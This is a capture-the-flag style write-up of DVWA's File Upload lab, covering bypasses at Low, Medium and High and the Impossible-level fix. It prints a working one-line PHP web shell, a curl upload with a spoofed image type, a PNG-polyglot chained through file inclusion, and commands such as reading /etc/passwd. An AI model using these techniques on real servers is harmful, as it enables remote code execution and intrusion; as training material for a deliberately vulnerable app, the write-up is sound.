# File Upload (DVWA Writeup)

| | |
|---|---|
| **Vulnerability** | File Upload |
| **OWASP** | A05:2021 – Security Misconfiguration |
| **Levels** | Low, Medium, High, and the Impossible fix |
| **Tools** | A web browser, `curl` |
| **You will learn** | How a weak upload form lets you put a script on the server |

## The idea

The upload page is meant for images. But if you can put a `.php` file on the server and then open it in your browser, the server runs it as code — a **web shell** that executes whatever you ask. Our shell is one line:

```php
<?php system($_GET["c"]); ?>
```

It runs the shell command you pass as `?c=...`.

Log in as `admin` / `password`, set the level in **DVWA Security**, then use the upload form.

> On a real lab, delete your uploaded shells afterwards.

## Low

The Low code saves whatever you send, with no checks:

```php
$target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );
move_uploaded_file( $_FILES[ 'uploaded' ][ 'tmp_name' ], $target_path );
```

Upload `shell.php` (the one line above). DVWA replies:

```
../../hackable/uploads/shell.php succesfully uploaded!
```

Now open it and run a command:

```
/hackable/uploads/shell.php?c=id
```

Real output:

```
uid=102(_dvwa) gid=102(_dvwa) groups=102(_dvwa)
```

You are running commands on the server. `?c=head -2 /etc/passwd` reads files, and so on.

## Medium

Medium checks the file's type — but it trusts the type the browser *claims*, which you control:

```php
if( ( $uploaded_type == "image/jpeg" || $uploaded_type == "image/png" ) && ( $uploaded_size < 100000 ) ) {
```

Send the same `shell.php`, but set its content-type to `image/jpeg`. In Burp or `curl` that is one field:

```bash
curl ... -F "uploaded=@shell.php;type=image/jpeg" -F "Upload=Upload" .../upload/
```

The name is still `shell.php`, so it still runs:

```
../../hackable/uploads/shell.php succesfully uploaded!
uid=102(_dvwa) gid=102(_dvwa) groups=102(_dvwa)
```

Lesson: the browser's declared type is not proof of anything.

## High

High checks the real **extension** and that the file is a real image (`getimagesize`):

```php
if( ( strtolower($uploaded_ext) == "jpg" || ... == "png" ) && ($uploaded_size < 100000) && getimagesize($uploaded_tmp) ) {
```

A `.php` is now refused. The trick has two steps:

1. Take a **real PNG** and append the PHP code to the end of it, then name it `shell.png`. It is still a valid image (so `getimagesize` passes) and the extension is `.png` (allowed), so it uploads:

   ```
   ../../hackable/uploads/shell.png succesfully uploaded!
   ```

2. A `.png` won't run as PHP on its own — the web server sends it as an image. So run it through the **File Inclusion** vulnerability, which *does* execute whatever it opens. With the `file://` wrapper (which also beats File Inclusion High):

   ```
   /vulnerabilities/fi/?page=file:///usr/share/dvwa/hackable/uploads/shell.png&c=id
   ```

   Real output:

   ```
   uid=102(_dvwa) gid=102(_dvwa) groups=102(_dvwa)
   ```

One weak upload plus one file-inclusion bug equals full code execution. This is why bugs are more dangerous together than alone.

## The fix — Impossible

```php
$target_file = md5( uniqid() . $uploaded_name ) . '.' . $uploaded_ext;
...
$img = imagecreatefrompng( $uploaded_tmp );   // re-draw the image
imagepng( $img, $temp_file, 9 );
```

Three real defences:

1. **Re-encode the image.** The server reads the picture and writes a fresh copy. Any PHP you appended is thrown away — only real pixels survive.
2. **A random name** (`md5(uniqid()...)`), so you can't guess the path, and the extension is forced.
3. **A CSRF token**, plus the extension, size and `getimagesize` checks.

The key idea: don't trust the file. Rebuild it, rename it, and store uploads where they can't be run as code.

## Common mistakes

- **A broken image at High.** The file must still open as a real image, or `getimagesize` fails. Append the PHP *after* a valid image.
- **Expecting `.png` to run by itself.** It won't — you need the File Inclusion step.
- **Leaving shells behind.** Delete them when you're done.

## Practice

At Low, upload a shell and get an interactive feel for it: `?c=uname -a`, `?c=ls -la /var/www`, `?c=whoami`. Which user are you, and what can that user read?

---

[← File Inclusion](../file-inclusion/README.md) | [All DVWA writeups](../README.md) | [Insecure CAPTCHA →](../insecure-captcha/README.md)
